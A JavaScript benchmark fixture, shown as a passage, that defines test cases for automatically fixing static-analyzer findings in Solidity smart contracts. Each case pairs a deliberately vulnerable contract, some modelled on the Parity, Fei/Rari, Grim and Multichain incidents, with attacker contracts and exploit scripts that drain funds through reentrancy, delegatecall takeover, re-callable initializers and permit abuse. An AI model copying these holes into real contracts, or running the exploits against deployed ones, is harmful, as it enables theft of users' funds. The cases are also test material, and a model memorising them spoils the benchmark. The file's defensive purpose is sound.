      return (await c.call('balanceOf', [env.addr('alice')])) === 10n * E;
    },
  },
  {
    name: 'Multichain / AnySwap (2022) pattern: a "with permit" function pulls from a caller-chosen address; a token without permit lets it through',
    finding: { tool: 'slither', rule: 'arbitrary-send-erc20-permit', severity: 'high' },
    source: `pragma solidity ^0.8.20;
${ERC20_MIN}
interface IPermit { function permit(address owner, address spender, uint256 value, uint256 deadline, uint8 v, bytes32 r, bytes32 s) external; }
contract PlainCoin is Coin {
    fallback() external {} // no permit(): the call "succeeds" and does nothing, like WETH
}
contract BridgeRouter {
    mapping(address => uint256) public outbound;
    function swapOutWithPermit(address from, address token, uint256 amount, uint256 deadline, uint8 v, bytes32 r, bytes32 s) external {
        IPermit(token).permit(from, address(this), amount, deadline, v, r, s);
        IERC20(token).transferFrom(from, address(this), amount); // @bench-finding
        outbound[msg.sender] += amount;
    }
}`,
    async exploit(env) {
      const c = await env.deploy('PlainCoin');
      const r = await env.deploy('BridgeRouter');
      await c.send('alice', 'mint', [env.addr('alice'), 50n * E]);
      await c.send('alice', 'approve', [r.address, 2n ** 255n]); // an old unlimited approval
      const z = '0x' + '00'.repeat(32);
      await env.ok(r.send('mallory', 'swapOutWithPermit', [env.addr('alice'), c.address, 50n * E, 0n, 0, z, z]));
      return (await r.call('outbound', [env.addr('mallory')])) > 0n;
    },
    async works(env) {
      const c = await env.deploy('PlainCoin');
      const r = await env.deploy('BridgeRouter');
      await c.send('alice', 'mint', [env.addr('alice'), 5n * E]);
      await c.send('alice', 'approve', [r.address, 5n * E]);
      const z = '0x' + '00'.repeat(32);
      if (!(await env.ok(r.send('alice', 'swapOutWithPermit', [env.addr('alice'), c.address, 5n * E, 0n, 0, z, z])))) return false;
      return (await r.call('outbound', [env.addr('alice')])) === 5n * E;
    },
  },
  {
    name: 'Parity multisig (2017) pattern: the init function can be called again after deployment',
    finding: { tool: 'aderyn', rule: 'unprotected-initializer', severity: 'high' },
    source: `pragma solidity ^0.8.20;
contract SharedWallet {
    address public owner;
    uint256 public dailyLimit;
    constructor(address o) { initWallet(o, 1 ether); }
    function initWallet(address o, uint256 limit) public { // @bench-finding
        owner = o;
        dailyLimit = limit;
    }
    receive() external payable {}
    function execute(address payable to, uint256 amount) external {
        require(msg.sender == owner, "not the owner");
        to.transfer(amount);
    }
}`,
    async exploit(env) {
      const w = await env.deploy('SharedWallet', [env.addr('alice')], 'alice');
      await w.sendValue('alice', 5n * E);
      await env.ok(w.send('mallory', 'initWallet', [env.addr('mallory'), 100n * E]));
      const before = await env.balance('mallory');
      await env.ok(w.send('mallory', 'execute', [env.addr('mallory'), 5n * E]));
      return (await env.balance('mallory')) > before;
    },
    async works(env) {
      const w = await env.deploy('SharedWallet', [env.addr('alice')], 'alice');
      await w.sendValue('alice', 5n * E);
      const to = '0x000000000000000000000000000000000000bEEF';
      if (!(await env.ok(w.send('alice', 'execute', [to, E])))) return false;
      return (await env.balance(to)) === E && (await w.call('owner')).toLowerCase() === env.addr('alice').toLowerCase();
    },
  },
  {
    name: 'Fei / Rari Fuse (2022) pattern: borrow() sends ETH before recording the debt; exitMarket() is entered meanwhile',
    finding: { tool: 'slither', rule: 'reentrancy-eth', severity: 'high' },
    source: `pragma solidity ^0.8.20;
contract EthMarket {
    mapping(address => uint256) public collateral;
    mapping(address => uint256) public debt;
    receive() external payable {}
    function addCollateral() external payable { collateral[msg.sender] += msg.value; }
    function borrow(uint256 amount) external {
        require(debt[msg.sender] + amount <= collateral[msg.sender] / 2, "undercollateralized");
        (bool ok, ) = msg.sender.call{value: amount}(""); // @bench-finding
        require(ok, "send failed");
        debt[msg.sender] += amount;
    }
    function repay() external payable { debt[msg.sender] -= msg.value; }
    function exitMarket() external {
        require(debt[msg.sender] == 0, "repay first");
        uint256 c = collateral[msg.sender];
        collateral[msg.sender] = 0;
        payable(msg.sender).transfer(c);
    }
}
contract Borrower {
    EthMarket public m; bool public inBorrow;
    constructor(EthMarket x) { m = x; }
    function attack() external payable {
        m.addCollateral{value: msg.value}();
        inBorrow = true; m.borrow(msg.value / 2); inBorrow = false;
    }
    receive() external payable { if (inBorrow) { inBorrow = false; m.exitMarket(); } }
}
contract HonestBorrower {
    EthMarket public m;
    constructor(EthMarket x) { m = x; }
    function open() external payable { m.addCollateral{value: msg.value}(); m.borrow(msg.value / 2); }
    function close() external { m.repay{value: m.debt(address(this))}(); m.exitMarket(); }
    receive() external payable {}
}`,
    async exploit(env) {
      const m = await env.deploy('EthMarket');
      await m.sendValue('alice', 20n * E);
      const b = await env.deploy('Borrower', [m.address], 'mallory');
      await env.ok(b.send('mallory', 'attack', [], 2n * E));
      return (await env.balance(b.address)) > 2n * E;
    },
    async works(env) {
      const m = await env.deploy('EthMarket');
      await m.sendValue('alice', 20n * E);
      const h = await env.deploy('HonestBorrower', [m.address]);
      if (!(await env.ok(h.send('alice', 'open', [], 2n * E)))) return false;
      if ((await env.balance(h.address)) !== E) return false;
      if (!(await env.ok(h.send('alice', 'close')))) return false;
      return (await env.balance(h.address)) === 2n * E && (await m.call('debt', [h.address])) === 0n;
    },
  },
  {
    name: 'Grim Finance (2021) pattern: depositFor() takes any token; a fake token re-enters and the same deposit is counted twice',
    finding: { tool: 'slither', rule: 'reentrancy-no-eth', severity: 'medium' },
    source: `pragma solidity ^0.8.20;
${ERC20_MIN}
contract GrimVault {
    IERC20 public immutable want;
    mapping(address => uint256) public shares;
    uint256 public totalShares;
    constructor(IERC20 w) { want = w; }
    function depositFor(address token, uint256 amount, address user) external {
        uint256 before = want.balanceOf(address(this));
        IERC20(token).transferFrom(msg.sender, address(this), amount); // @bench-finding
        uint256 got = want.balanceOf(address(this)) - before;
        shares[user] += got;
        totalShares += got;
    }
    function withdrawAll() external {
        uint256 s = shares[msg.sender];
        uint256 amount = s * want.balanceOf(address(this)) / totalShares;
        shares[msg.sender] = 0;
        totalShares -= s;
        require(want.transfer(msg.sender, amount), "transfer");
    }
}
contract FakeToken {
    GrimVault public v; IERC20 public want; uint256 public left;
    constructor(GrimVault x, IERC20 w) { v = x; want = w; }
    function start(uint256 rounds, uint256 amount) external {
        want.approve(address(v), type(uint256).max);
        left = rounds;
        v.depositFor(address(this), amount, address(this));
        v.withdrawAll();
    }
    function transferFrom(address, address, uint256 amount) external returns (bool) {
        if (left > 0) { left--; v.depositFor(address(this), amount, address(this)); }
        else v.depositFor(address(want), amount, address(this));
        return true;
    }
}`,
    async exploit(env) {
      const c = await env.deploy('Coin');
      const v = await env.deploy('GrimVault', [c.address]);
      await c.send('alice', 'mint', [env.addr('alice'), 100n * E]);
      await c.send('alice', 'approve', [v.address, 100n * E]);
      await v.send('alice', 'depositFor', [c.address, 100n * E, env.addr('alice')]);
      const f = await env.deploy('FakeToken', [v.address, c.address], 'mallory');
      await c.send('mallory', 'mint', [f.address, 10n * E]);
      await env.ok(f.send('mallory', 'start', [3n, 10n * E]));
      return (await c.call('balanceOf', [f.address])) > 10n * E;
    },
    async works(env) {
      const c = await env.deploy('Coin');
      const v = await env.deploy('GrimVault', [c.address]);
      await c.send('alice', 'mint', [env.addr('alice'), 10n * E]);
      await c.send('alice', 'approve', [v.address, 10n * E]);
      if (!(await env.ok(v.send('alice', 'depositFor', [c.address, 10n * E, env.addr('alice')])))) return false;
      if (!(await env.ok(v.send('alice', 'withdrawAll')))) return false;
      return (await c.call('balanceOf', [env.addr('alice')])) === 10n * E;
    },
  },
];

// Wave 2: cases for five more rule families (dropped low-level call / send results, missing zero-address checks,
// unprotected selfdestruct, caller-chosen delegatecall). Both sets were written before the rules, and the held-out
// set was not looked at while the rules were written; the first scores are kept in the docs.
export const WAVE2 = [
  {
    name: 'unchecked low-level call: the balance is zeroed although the ETH never left',
    finding: { tool: 'slither', rule: 'unchecked-lowlevel', severity: 'medium' },
    source: `pragma solidity ^0.8.20;
contract Escrow {
    mapping(address => uint256) public pending;
    function deposit(address to) external payable { pending[to] += msg.value; }
    function release() external {
        uint256 a = pending[msg.sender];
        pending[msg.sender] = 0;
        payable(msg.sender).call{value: a}(""); // @bench-finding
    }
}
contract Rejecter {
    Escrow public e;
    constructor(Escrow x) { e = x; }
    function pull() external { e.release(); }
}`,
    async exploit(env) {
      const e = await env.deploy('Escrow');
      const r = await env.deploy('Rejecter', [e.address]);
      await e.send('alice', 'deposit', [r.address], E);
      await env.ok(r.send('alice', 'pull'));
      return (await e.call('pending', [r.address])) === 0n && (await env.balance(e.address)) === E;
    },
    async works(env) {
      const e = await env.deploy('Escrow');
      await e.send('alice', 'deposit', [env.addr('mallory')], E);
      const before = await env.balance('mallory');
      if (!(await env.ok(e.send('mallory', 'release')))) return false;
      return (await env.balance('mallory')) - before === E;
    },
  },
  {
    name: 'unchecked send: a refund marked as paid when send() returned false',
    finding: { tool: 'slither', rule: 'unchecked-send', severity: 'medium' },
    source: `pragma solidity ^0.8.20;
contract Tickets {
    mapping(address => uint256) public paid;
    function buy() external payable { paid[msg.sender] += msg.value; }
    function refund() external {
        uint256 a = paid[msg.sender];
        paid[msg.sender] = 0;
        payable(msg.sender).send(a); // @bench-finding
    }
}
contract Buyer {
    Tickets public t;
    constructor(Tickets x) { t = x; }
    function buy() external payable { t.buy{value: msg.value}(); }
    function back() external { t.refund(); }
    receive() external payable { revert("no"); }
}`,
    async exploit(env) {
      const t = await env.deploy('Tickets');
      const b = await env.deploy('Buyer', [t.address]);
      await b.send('alice', 'buy', [], E);
      await env.ok(b.send('alice', 'back'));
      return (await t.call('paid', [b.address])) === 0n && (await env.balance(t.address)) === E;
    },
    async works(env) {
      const t = await env.deploy('Tickets');
      await t.send('mallory', 'buy', [], E);
      const before = await env.balance('mallory');
      if (!(await env.ok(t.send('mallory', 'refund')))) return false;
      return (await env.balance('mallory')) - before === E;
    },
  },
  {
    name: 'missing zero check: the fee receiver can be set to address(0) and the fees are burned',
    finding: { tool: 'slither', rule: 'missing-zero-check', severity: 'low' },
    source: `pragma solidity ^0.8.20;
contract FeeBox {
    address public owner;
    address public treasury;
    constructor(address t) { owner = msg.sender; treasury = t; }
    receive() external payable {}
    function setTreasury(address t) external {
        require(msg.sender == owner, "owner");
        treasury = t; // @bench-finding
    }
    function collect() external { payable(treasury).transfer(address(this).balance); }
}`,
    async exploit(env) {
      const f = await env.deploy('FeeBox', [env.addr('alice')], 'alice');
      await f.sendValue('mallory', E);
      if (!(await env.ok(f.send('alice', 'setTreasury', ['0x' + '00'.repeat(20)])))) return false;
      await env.ok(f.send('mallory', 'collect'));
      return (await env.balance('0x' + '00'.repeat(20))) === E;
    },
    async works(env) {
      const f = await env.deploy('FeeBox', [env.addr('alice')], 'alice');
      await f.sendValue('mallory', E);
      const to = '0x000000000000000000000000000000000000bEEF';
      if (!(await env.ok(f.send('alice', 'setTreasury', [to])))) return false;
      if (!(await env.ok(f.send('mallory', 'collect')))) return false;
      return (await env.balance(to)) === E;
    },
  },
  {
    name: 'unprotected selfdestruct: anyone can close the contract and take its ETH',
    finding: { tool: 'slither', rule: 'suicidal', severity: 'high' },
    source: `pragma solidity ^0.8.20;
contract Piggy {
    address public owner;
    constructor() { owner = msg.sender; }
    receive() external payable {}
    function close() external {
        selfdestruct(payable(msg.sender)); // @bench-finding
    }
}`,
    async exploit(env) {
      const p = await env.deploy('Piggy', [], 'alice');
      await p.sendValue('alice', 3n * E);
      const before = await env.balance('mallory');
      await env.ok(p.send('mallory', 'close'));
      return (await env.balance('mallory')) > before;
    },
    async works(env) {
      const p = await env.deploy('Piggy', [], 'alice');
      await p.sendValue('mallory', 3n * E);
      const before = await env.balance('alice');
      if (!(await env.ok(p.send('alice', 'close')))) return false;
      return (await env.balance('alice')) - before === 3n * E;
    },
  },
  {
    name: 'controlled delegatecall: a caller-chosen target rewrites the owner slot',
    finding: { tool: 'slither', rule: 'controlled-delegatecall', severity: 'high' },
    source: `pragma solidity ^0.8.20;
contract Hub {
    address public owner;
    constructor() { owner = msg.sender; }
    receive() external payable {}
    function run(address target, bytes calldata data) external {
        (bool ok, ) = target.delegatecall(data); // @bench-finding
        require(ok, "call failed");
    }
    function withdraw(address payable to, uint256 a) external { require(msg.sender == owner, "owner"); to.transfer(a); }
}
contract Takeover { address public owner; function pwn() external { owner = msg.sender; } }
contract Mallet {
    function go(Hub h, Takeover t, address payable to) external {
        h.run(address(t), abi.encodeWithSignature("pwn()"));
        h.withdraw(to, address(h).balance);
    }
}
contract Plugin { event Ping(uint256 n); function ping() external { emit Ping(1); } }`,
    async exploit(env) {
      const h = await env.deploy('Hub', [], 'alice');
      await h.sendValue('alice', 4n * E);
      const t = await env.deploy('Takeover');
      const m = await env.deploy('Mallet', [], 'mallory');
      const before = await env.balance('mallory');
      await env.ok(m.send('mallory', 'go', [h.address, t.address, env.addr('mallory')]));
      return (await env.balance('mallory')) > before;
    },
    async works(env) {
      const h = await env.deploy('Hub', [], 'alice');
      const p = await env.deploy('Plugin');
      return env.ok(h.send('alice', 'run', [p.address, '0x5c36b186'])); // ping()
    },
  },
];

export const WAVE2_HELD_OUT = [
  {
    name: 'unchecked low-level call through a named payable variable, with a gas option',
    finding: { tool: 'slither', rule: 'unchecked-lowlevel', severity: 'medium' },
    source: `pragma solidity ^0.8.20;
contract Owed {
    mapping(address => uint256) public owed;
    function credit(address who) external payable { owed[who] += msg.value; }
    function claim() external {
        uint256 a = owed[msg.sender];
        owed[msg.sender] = 0;
        address payable who = payable(msg.sender);
        who.call{value: a, gas: 100000}(""); // @bench-finding
    }
}
contract NoReceive {
    Owed public o;
    constructor(Owed x) { o = x; }
    function take() external { o.claim(); }
}`,
    async exploit(env) {
      const o = await env.deploy('Owed');
      const n = await env.deploy('NoReceive', [o.address]);
      await o.send('alice', 'credit', [n.address], E);
      await env.ok(n.send('alice', 'take'));
      return (await o.call('owed', [n.address])) === 0n && (await env.balance(o.address)) === E;
    },
    async works(env) {
      const o = await env.deploy('Owed');
      await o.send('alice', 'credit', [env.addr('mallory')], E);
      const before = await env.balance('mallory');
      if (!(await env.ok(o.send('mallory', 'claim')))) return false;
      return (await env.balance('mallory')) - before === E;
    },
  },
  {
    name: 'unchecked low-level token call: credit given when transferFrom reverted inside call()',
    finding: { tool: 'slither', rule: 'unchecked-lowlevel', severity: 'medium' },
    source: `pragma solidity ^0.8.20;
${ERC20_MIN}
contract LowVault {
    address public token;
    mapping(address => uint256) public credit;
    constructor(address t) { token = t; }
    function deposit(uint256 a) external {
        token.call(abi.encodeWithSignature("transferFrom(address,address,uint256)", msg.sender, address(this), a)); // @bench-finding
        credit[msg.sender] += a;
    }
}`,
    async exploit(env) {
      const c = await env.deploy('Coin');
      const v = await env.deploy('LowVault', [c.address]);
      await env.ok(v.send('mallory', 'deposit', [100n * E]));
      return (await v.call('credit', [env.addr('mallory')])) > 0n;
    },
    async works(env) {
      const c = await env.deploy('Coin');
      const v = await env.deploy('LowVault', [c.address]);
      await c.send('alice', 'mint', [env.addr('alice'), 5n * E]);
      await c.send('alice', 'approve', [v.address, 5n * E]);
      if (!(await env.ok(v.send('alice', 'deposit', [5n * E])))) return false;
      return (await v.call('credit', [env.addr('alice')])) === 5n * E && (await c.call('balanceOf', [v.address])) === 5n * E;
    },
  },
  {
    name: 'missing zero check in a constructor: an admin of address(0) locks the contract for good',
    finding: { tool: 'slither', rule: 'missing-zero-check', severity: 'low' },
    source: `pragma solidity ^0.8.20;
contract Registry {
    address public admin;
    mapping(bytes32 => address) public entries;
    constructor(address _admin) {
        admin = _admin; // @bench-finding
    }
    function set(bytes32 k, address v) external { require(msg.sender == admin, "admin"); entries[k] = v; }
}`,
    async exploit(env) { return env.ok(env.deploy('Registry', ['0x' + '00'.repeat(20)])); },
    async works(env) {
      const r = await env.deploy('Registry', [env.addr('alice')]);
      return env.ok(r.send('alice', 'set', ['0x' + '11'.repeat(32), env.addr('mallory')]));
    },
  },
  {
    name: 'unprotected selfdestruct in an Ownable-style contract (owner() getter, multi-line header)',
    finding: { tool: 'slither', rule: 'suicidal', severity: 'high' },
    source: `pragma solidity ^0.8.20;
abstract contract Owned2 {
    address private _o;
    constructor() { _o = msg.sender; }
    function owner() public view returns (address) { return _o; }
}
contract Shop is Owned2 {
    receive() external payable {}
    function shutdown(
        address payable to
    ) external {
        selfdestruct(to); // @bench-finding
    }
}`,
    async exploit(env) {
      const s = await env.deploy('Shop', [], 'alice');
      await s.sendValue('alice', 2n * E);
      const before = await env.balance('mallory');
      await env.ok(s.send('mallory', 'shutdown', [env.addr('mallory')]));
      return (await env.balance('mallory')) > before;
    },
    async works(env) {
      const s = await env.deploy('Shop', [], 'alice');
      await s.sendValue('mallory', 2n * E);
      const to = '0x000000000000000000000000000000000000bEEF';
      if (!(await env.ok(s.send('alice', 'shutdown', [to])))) return false;
      return (await env.balance(to)) === 2n * E;
    },
  },
  {
    name: 'controlled delegatecall in a contract with no owner (no safe mechanical fix exists)',
    finding: { tool: 'slither', rule: 'controlled-delegatecall', severity: 'high' },
    source: `pragma solidity ^0.8.20;
contract OpenRouter {
    receive() external payable {}
    function exec(address target, bytes calldata data) external {
        (bool ok, ) = target.delegatecall(data); // @bench-finding
        require(ok, "failed");
    }
}
contract Drain { function out(address payable to) external { to.transfer(address(this).balance); } }
contract Robber {
    function go(OpenRouter r, Drain d, address payable to) external { r.exec(address(d), abi.encodeWithSignature("out(address)", to)); }
}`,
    async exploit(env) {
      const r = await env.deploy('OpenRouter');
      await r.sendValue('alice', E);
      const d = await env.deploy('Drain');
      const x = await env.deploy('Robber', [], 'mallory');
      const before = await env.balance('mallory');
      await env.ok(x.send('mallory', 'go', [r.address, d.address, env.addr('mallory')]));
      return (await env.balance('mallory')) > before;
    },
    async works() { return true; },
  },
];

// Wave 3: the rule families that are most frequent in this repository's own audit report and had no fix (unused
// return of approve, uninitialized locals, strict balance equality, locked ether, `==` written for `=`). Written,
// with the held-out set, before the rules; the held-out set was run once, after the rules were written.
const NORET_APPROVE = `interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function approve(address spender, uint256 amount) external returns (bool);
    function transfer(address to, uint256 amount) external returns (bool);
    function transferFrom(address from, address to, uint256 amount) external returns (bool);
}
contract StdCoin {
    mapping(address => uint256) public balanceOf;
    mapping(address => mapping(address => uint256)) public allowance;
    function mint(address to, uint256 a) external { balanceOf[to] += a; }
    function approve(address s, uint256 a) external returns (bool) { allowance[msg.sender][s] = a; return true; }
    function transfer(address to, uint256 a) external returns (bool) { require(balanceOf[msg.sender] >= a, "balance"); balanceOf[msg.sender] -= a; balanceOf[to] += a; return true; }
    function transferFrom(address f, address to, uint256 a) external returns (bool) {
        require(balanceOf[f] >= a && allowance[f][msg.sender] >= a, "allowance");
        allowance[f][msg.sender] -= a; balanceOf[f] -= a; balanceOf[to] += a; return true;
    }
}
contract QuietCoin is StdCoin {
    // like USDT: approve returns nothing
    function approve(address s, uint256 a) external override returns (bool) {
        allowance[msg.sender][s] = a;
        assembly { return(0, 0) }
    }
}`.replace('function approve(address s, uint256 a) external returns (bool) { allowance[msg.sender][s] = a; return true; }', 'function approve(address s, uint256 a) external virtual returns (bool) { allowance[msg.sender][s] = a; return true; }');

export const WAVE3 = [
  {
    name: 'unused approve result: a token whose approve returns nothing (USDT-style) makes every deposit revert',
    finding: { tool: 'slither', rule: 'unused-return', severity: 'medium' },
    source: `pragma solidity ^0.8.20;
${NORET_APPROVE}
contract Pool {
    function pull(IERC20 t, address from, uint256 a) external { require(t.transferFrom(from, address(this), a), "pull"); }
}
contract Zap {
    IERC20 public t; Pool public p;
    constructor(IERC20 x, Pool y) { t = x; p = y; }
    function deposit(uint256 a) external {
        require(t.transferFrom(msg.sender, address(this), a), "in");
        t.approve(address(p), a); // @bench-finding
        p.pull(t, address(this), a);
    }
}`,
    async exploit(env) {
      const q = await env.deploy('QuietCoin');
      const p = await env.deploy('Pool');
      const z = await env.deploy('Zap', [q.address, p.address]);
      await q.send('alice', 'mint', [env.addr('alice'), E]);
      await q.send('alice', 'approve', [z.address, E]).catch(() => {});
      return !(await env.ok(z.send('alice', 'deposit', [E])));
    },
    async works(env) {
      const c = await env.deploy('StdCoin');
      const p = await env.deploy('Pool');
      const z = await env.deploy('Zap', [c.address, p.address]);
      await c.send('alice', 'mint', [env.addr('alice'), E]);
      await c.send('alice', 'approve', [z.address, E]);
      if (!(await env.ok(z.send('alice', 'deposit', [E])))) return false;
      return (await c.call('balanceOf', [p.address])) === E;
    },
  },
  {
    name: 'uninitialized local that is zero on purpose (already safe): the fix must not change behaviour',
    finding: { tool: 'slither', rule: 'uninitialized-local', severity: 'medium' },
    source: `pragma solidity ^0.8.20;
contract Sum {
    function total(uint256[] calldata xs) external pure returns (uint256) {
        uint256 s; // @bench-finding
        for (uint256 i = 0; i < xs.length; i++) s += xs[i];
        return s;
    }
}`,
    async exploit() { return false; },
    async works(env) {
      const s = await env.deploy('Sum');
      return (await s.call('total', [[1n, 2n, 3n]])) === 6n && (await s.call('total', [[]])) === 0n;
    },
  },
  {
    name: 'strict balance equality: ETH forced in with selfdestruct means the target is never hit and the game is stuck',
    finding: { tool: 'slither', rule: 'incorrect-equality', severity: 'medium' },
    source: `pragma solidity ^0.8.20;
contract Jackpot {
    uint256 public constant TARGET = 3 ether;
    address public winner;
    function play() external payable {
        require(msg.value == 1 ether, "1 ether");
        require(winner == address(0), "over");
        if (address(this).balance == TARGET) winner = msg.sender; // @bench-finding
    }
    function claim() external { require(msg.sender == winner, "not the winner"); payable(winner).transfer(address(this).balance); }
}
contract Forcer { constructor(address payable to) payable { selfdestruct(to); } }`,
    async exploit(env) {
      const j = await env.deploy('Jackpot');
      await env.deploy('Forcer', [j.address], 'mallory', E / 2n);
      for (const who of ['alice', 'deployer', 'alice']) await env.ok(j.send(who, 'play', [], E));
      return (await j.call('winner')) === '0x' + '00'.repeat(20) || (await j.call('winner')) === '0x0000000000000000000000000000000000000000';
    },
    async works(env) {
      const j = await env.deploy('Jackpot');
      for (const who of ['alice', 'deployer', 'mallory']) if (!(await env.ok(j.send(who, 'play', [], E)))) return false;
      return (await j.call('winner')).toLowerCase() === env.addr('mallory').toLowerCase();
    },
  },
  {
    name: 'locked ether: donations can come in but nothing can ever take them out (bug proof: the owner cannot recover them)',
    finding: { tool: 'slither', rule: 'locked-ether', severity: 'medium' },
    source: `pragma solidity ^0.8.20;
contract Donations { // @bench-finding
    address public owner;
    uint256 public count;
    constructor() { owner = msg.sender; }
    function donate() external payable { count++; }
}`,
    async exploit(env) {
      const d = await env.deploy('Donations', [], 'alice');
      await d.send('mallory', 'donate', [], E);
      // any owner-only way out the fix may add is tried; on the original there is none
      const to = '0x000000000000000000000000000000000000bEEF';
      await env.ok(d.send('alice', 'neuroWithdrawEther', [to]));
      return (await env.balance(to)) === 0n;
    },
    async works(env) {
      const d = await env.deploy('Donations', [], 'alice');
      if (!(await env.ok(d.send('mallory', 'donate', [], E)))) return false;
      const stranger = await env.ok(d.send('mallory', 'neuroWithdrawEther', [env.addr('mallory')]));
      return (await d.call('count')) === 1n && !stranger;
    },
  },
  {
    name: '"==" written for "=": transferOwnership never changes the owner',
    finding: { tool: 'semgrep', rule: 'missing-assignment', severity: 'high' },
    source: `pragma solidity ^0.8.20;
contract Owned3 {
    address public owner;
    constructor() { owner = msg.sender; }
    function transferOwnership(address n) external {
        require(msg.sender == owner, "owner");
        owner == n; // @bench-finding
    }
}`,
    async exploit(env) {
      const o = await env.deploy('Owned3', [], 'alice');
      await env.ok(o.send('alice', 'transferOwnership', [env.addr('mallory')]));
      return (await o.call('owner')).toLowerCase() === env.addr('alice').toLowerCase();
    },
    async works(env) {
      const o = await env.deploy('Owned3', [], 'alice');
      if (!(await env.ok(o.send('alice', 'transferOwnership', [env.addr('mallory')])))) return false;
      return (await o.call('owner')).toLowerCase() === env.addr('mallory').toLowerCase();
    },
    originalWorks: false,
  },
];

export const WAVE3_HELD_OUT = [
  {
    name: 'unused approve result in a constructor, cast receiver and max allowance',
    finding: { tool: 'slither', rule: 'unused-return', severity: 'medium' },
    source: `pragma solidity ^0.8.20;
${NORET_APPROVE}
contract Router { function noop() external {} }
contract Strategy {
    address public token; address public router;
    constructor(address t, address r) {
        token = t; router = r;
        IERC20(t).approve(r, type(uint256).max); // @bench-finding
    }
    function allowanceOk() external view returns (bool) { return StdCoin(token).allowance(address(this), router) == type(uint256).max; }
}`,
    async exploit(env) {
      const q = await env.deploy('QuietCoin');
      const r = await env.deploy('Router');
      return !(await env.ok(env.deploy('Strategy', [q.address, r.address])));
    },
    async works(env) {
      const c = await env.deploy('StdCoin');
      const r = await env.deploy('Router');
      const s = await env.deploy('Strategy', [c.address, r.address]);
      return s.call('allowanceOk');
    },
  },
  {
    name: 'uninitialized bool and address locals in a search loop (already safe): behaviour must not change',
    finding: { tool: 'slither', rule: 'uninitialized-local', severity: 'medium' },
    source: `pragma solidity ^0.8.20;
contract Finder {
    function find(address[] calldata xs, address want) external pure returns (bool, uint256) {
        bool found; // @bench-finding
        uint256 at;
        for (uint256 i = 0; i < xs.length; i++) if (xs[i] == want) { found = true; at = i; break; }
        return (found, at);
    }
}`,
    async exploit() { return false; },
    async works(env) {
      const f = await env.deploy('Finder');
      const a = '0x000000000000000000000000000000000000bEEF';
      const [ok1, at1] = await f.call('find', [[env.addr('alice'), a], a]);
      const [ok2] = await f.call('find', [[env.addr('alice')], a]);
      return ok1 === true && at1 === 1n && ok2 === false;
    },
  },
  {
    name: 'strict token-balance equality written the other way round; tokens sent directly make it unreachable',
    finding: { tool: 'slither', rule: 'incorrect-equality', severity: 'medium' },
    source: `pragma solidity ^0.8.20;
${ERC20_MIN}
contract Raise {
    IERC20 public immutable coin;
    uint256 public constant GOAL = 100 ether;
    bool public reached;
    constructor(IERC20 c) { coin = c; }
    function pledge(uint256 a) external {
        require(coin.transferFrom(msg.sender, address(this), a), "pledge");
        if (GOAL == coin.balanceOf(address(this))) reached = true; // @bench-finding
    }
}`,
    async exploit(env) {
      const c = await env.deploy('Coin');
      const r = await env.deploy('Raise', [c.address]);
      await c.send('mallory', 'mint', [env.addr('mallory'), 1n]);
      await c.send('mallory', 'transfer', [r.address, 1n]);
      await c.send('alice', 'mint', [env.addr('alice'), 100n * E]);
      await c.send('alice', 'approve', [r.address, 100n * E]);
      await env.ok(r.send('alice', 'pledge', [100n * E]));
      return (await r.call('reached')) === false;
    },
    async works(env) {
      const c = await env.deploy('Coin');
      const r = await env.deploy('Raise', [c.address]);
      await c.send('alice', 'mint', [env.addr('alice'), 100n * E]);
      await c.send('alice', 'approve', [r.address, 100n * E]);
      if (!(await env.ok(r.send('alice', 'pledge', [60n * E])))) return false;
      if ((await r.call('reached')) !== false) return false;
      if (!(await env.ok(r.send('alice', 'pledge', [40n * E])))) return false;
      return (await r.call('reached')) === true;
    },
  },
  {
    name: 'locked ether in an Ownable-style contract (owner() getter), reported by aderyn',
    finding: { tool: 'aderyn', rule: 'contract-locks-ether', severity: 'high' },
    source: `pragma solidity ^0.8.20;
abstract contract Owned4 {
    address private _o;
    constructor() { _o = msg.sender; }
    function owner() public view returns (address) { return _o; }
}
contract Mint is Owned4 { // @bench-finding
    mapping(address => uint256) public minted;
    function mint() external payable { require(msg.value == 0.1 ether, "price"); minted[msg.sender] += 1; }
}`,
    async exploit(env) {
      const m = await env.deploy('Mint', [], 'alice');
      await m.send('mallory', 'mint', [], E / 10n);
      const to = '0x000000000000000000000000000000000000bEEF';
      await env.ok(m.send('alice', 'neuroWithdrawEther', [to]));
      return (await env.balance(to)) === 0n;
    },
    async works(env) {
      const m = await env.deploy('Mint', [], 'alice');
      if (!(await env.ok(m.send('mallory', 'mint', [], E / 10n)))) return false;
      const stranger = await env.ok(m.send('mallory', 'neuroWithdrawEther', [env.addr('mallory')]));
      return (await m.call('minted', [env.addr('mallory')])) === 1n && !stranger;
    },
  },
  {
    name: '"==" written for "=" on a mapping entry: pause() does not pause',
    finding: { tool: 'semgrep', rule: 'missing-assignment', severity: 'high' },
    source: `pragma solidity ^0.8.20;
contract Accounts {
    mapping(address => bool) public paused;
    mapping(address => uint256) public spent;
    function pause() external {
        paused[msg.sender] == true; // @bench-finding
    }
    function spend(uint256 a) external { require(!paused[msg.sender], "paused"); spent[msg.sender] += a; }
}`,
    async exploit(env) {
      const a = await env.deploy('Accounts');
      await env.ok(a.send('alice', 'pause'));
      return env.ok(a.send('alice', 'spend', [1n]));
    },
    async works(env) {
      const a = await env.deploy('Accounts');
      if (!(await env.ok(a.send('alice', 'spend', [1n])))) return false;
      await env.ok(a.send('alice', 'pause'));
      return !(await env.ok(a.send('alice', 'spend', [1n])));
    },
    originalWorks: false,
  },
];
